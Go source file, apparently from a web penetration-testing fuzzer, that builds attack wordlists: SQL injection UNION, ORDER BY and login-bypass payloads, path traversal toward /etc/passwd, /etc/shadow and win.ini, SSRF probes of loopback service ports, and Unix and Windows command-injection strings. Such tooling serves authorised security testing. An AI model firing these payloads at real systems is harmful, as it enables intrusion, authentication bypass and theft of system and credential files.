package intruder

import (
	"fmt"
	"strings"
)

// init merges the curated wordlist files into presetWordlists and appends
// systematically generated variants. Keeping the generated variants separate
// keeps the curated lists readable while still covering the large permutation
// spaces (UNION column counts, traversal depths, service ports, separators)
// that an operator would otherwise have to enumerate by hand.
func init() {
	for _, m := range []map[string][]string{
		sqliWordlists,
		xssWordlists,
		injectionWordlists,
		webWordlists,
		webExtraWordlists,
		matrixWordlists,
		encodingWordlists,
		finalWordlists,
		researchWordlists,
		expandedXSSWordlists,
		expandedWebWordlists,
		expandedInfraWordlists,
		expandedAuthWordlists,
		expandedClientWordlists,
		expandedMiscWordlists,
		expandedAPIWordlists,
		expandedMoreWordlists,
		expandedLabWordlists,
	} {
		for key, list := range m {
			presetWordlists[key] = append(presetWordlists[key], list...)
		}
	}
	for key, list := range generatedWordlists() {
		presetWordlists[key] = append(presetWordlists[key], list...)
	}
	for key, list := range buildQuickTestWordlists(presetWordlists) {
		presetWordlists[key] = append(presetWordlists[key], list...)
	}
	for key, list := range presetWordlists {
		presetWordlists[key] = dedupePayloads(list)
	}
}

func generatedWordlists() map[string][]string {
	out := map[string][]string{
		"sqli_order_by":          orderByPayloads(200),
		"sqli_obfuscation":       sqliWhitespaceVariants(),
		"sqli_auth_bypass":       authBypassVariants(),
		"path_traversal":         traversalVariants(),
		"ssrf_internal":          append(ssrfPortPayloads(), ssrfLoopbackPorts()...),
		"cmd_injection":          unixCommandVariants(),
		"cmd_injection_windows":  windowsCommandVariants(),
		"buffer_overflow":        bufferLengthPayloads(),
		"xss_encoded":            xssEncodedVariants(),
		"xss_tag_event_matrix":   xssTagEventMatrix(),
		"xss_script_payloads":    xssScriptBodies(),
		"xss_attribute_prefix":   xssAttributePrefixMatrix(),
		"lfi_wrapper_traversal":  lfiEncodedMatrix(),
		"sqli_union":             append(unionColumnPayloads(1, 60), sqliNumericUnion()...),
		"crlf_header_injection":  crlfVariants(),
		"open_redirect_bypasses": openRedirectVariants(),
	}
	return out
}

// unionColumnPayloads builds NULL-based UNION payloads for every column count.
func unionColumnPayloads(minCols, maxCols int) []string {
	var out []string
	for n := minCols; n <= maxCols; n++ {
		cols := strings.TrimSuffix(strings.Repeat("NULL,", n), ",")
		out = append(out,
			"' UNION SELECT "+cols+"-- -",
			`" UNION SELECT `+cols+`-- -`,
			"' UNION ALL SELECT "+cols+"-- -",
			"' UNION SELECT "+cols+"#",
		)
	}
	return out
}

func orderByPayloads(maxCol int) []string {
	var out []string
	for n := 1; n <= maxCol; n++ {
		out = append(out,
			fmt.Sprintf("' ORDER BY %d-- -", n),
			fmt.Sprintf("1 ORDER BY %d-- -", n),
			fmt.Sprintf("1' ORDER BY %d-- -", n),
		)
	}
	return out
}

// traversalVariants expands traversal units across depths and common targets.
func traversalVariants() []string {
	units := []string{
		"../",
		"..\\",
		"..%2f",
		"..%5c",
		"%2e%2e%2f",
		"%2e%2e/",
		"....//",
		"..;/",
		"..%252f",
		"..%c0%af",
	}
	targets := []string{
		"etc/passwd",
		"etc/shadow",
		"etc/hosts",
		"windows/win.ini",
		"windows/system32/drivers/etc/hosts",
		"boot.ini",
	}
	depths := []int{1, 2, 3, 4, 5, 6, 8, 10, 12, 15}
	var out []string
	for _, unit := range units {
		for _, depth := range depths {
			prefix := strings.Repeat(unit, depth)
			for _, target := range targets {
				out = append(out, prefix+target)
			}
		}
	}
	return out
}

// ssrfPortPayloads enumerates localhost/loopback across common service ports.
func ssrfPortPayloads() []string {
	ports := []int{
		21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 465, 587, 993, 995,
		1433, 1521, 2049, 2375, 2376, 3000, 3306, 3389, 5000, 5432, 5601,
		5672, 5984, 6379, 7001, 8000, 8008, 8080, 8081, 8086, 8161, 8443,
		8888, 9000, 9042, 9090, 9200, 9300, 11211, 27017, 50000,
	}
	var out []string
	for _, p := range ports {
		out = append(out,
			fmt.Sprintf("http://127.0.0.1:%d/", p),
			fmt.Sprintf("http://localhost:%d/", p),
		)
	}
	return out
}

func unixCommandVariants() []string {
	seps := []string{"; ", "| ", "|| ", "& ", "&& ", "%0a", "%0d%0a"}
	cmds := []string{"id", "whoami", "uname -a", "hostname", "cat /etc/passwd"}
	var out []string
	for _, sep := range seps {
		for _, cmd := range cmds {
			out = append(out, sep+cmd)
		}
	}
	for _, cmd := range cmds {
		out = append(out, "$("+cmd+")", "`"+cmd+"`")
	}
	return out
}

func windowsCommandVariants() []string {
	seps := []string{"& ", "&& ", "| ", "|| ", "%0a", "%0d%0a"}
	cmds := []string{"whoami", "dir", "hostname", "type C:\\Windows\\win.ini", "net user"}
	var out []string
	for _, sep := range seps {
		for _, cmd := range cmds {
			out = append(out, sep+cmd)
		}
	}
	return out
}

// bufferLengthPayloads provides increasing-length strings for length/limit
// fuzzing. Large but bounded so the payload map stays UI-friendly.
func bufferLengthPayloads() []string {
	sizes := []int{100, 500, 1000, 2000, 5000, 10000, 20000, 50000}
	var out []string
	for _, n := range sizes {
		out = append(out,
			strings.Repeat("A", n),
			strings.Repeat("%41", n/2),
			strings.Repeat("../", n/3)+"etc/passwd",
		)
	}
	return out
}

// authBypassVariants combines quote style, tautology and comment terminator.
func authBypassVariants() []string {
	leads := []string{"'", `"`, "')", `")`}
	conditions := []string{"1=1", "'1'='1", `"1"="1`, "1 LIKE 1", "1 BETWEEN 0 AND 2"}
	comments := []string{"-- -", "#", "/*", ";--"}
	var out []string
	for _, lead := range leads {
		for _, cond := range conditions {
			for _, comment := range comments {
				out = append(out, lead+" OR "+cond+" "+comment)
				out = append(out, lead+" AND "+cond+" "+comment)
			}
		}
	}
	return out
}

// dedupePayloads removes duplicates while preserving first-seen order.
func dedupePayloads(list []string) []string {
	if len(list) < 2 {
		return list
	}
	seen := make(map[string]struct{}, len(list))
	out := list[:0]
	for _, p := range list {
		if _, ok := seen[p]; ok {
			continue
		}
		seen[p] = struct{}{}
		out = append(out, p)
	}
	return out
}
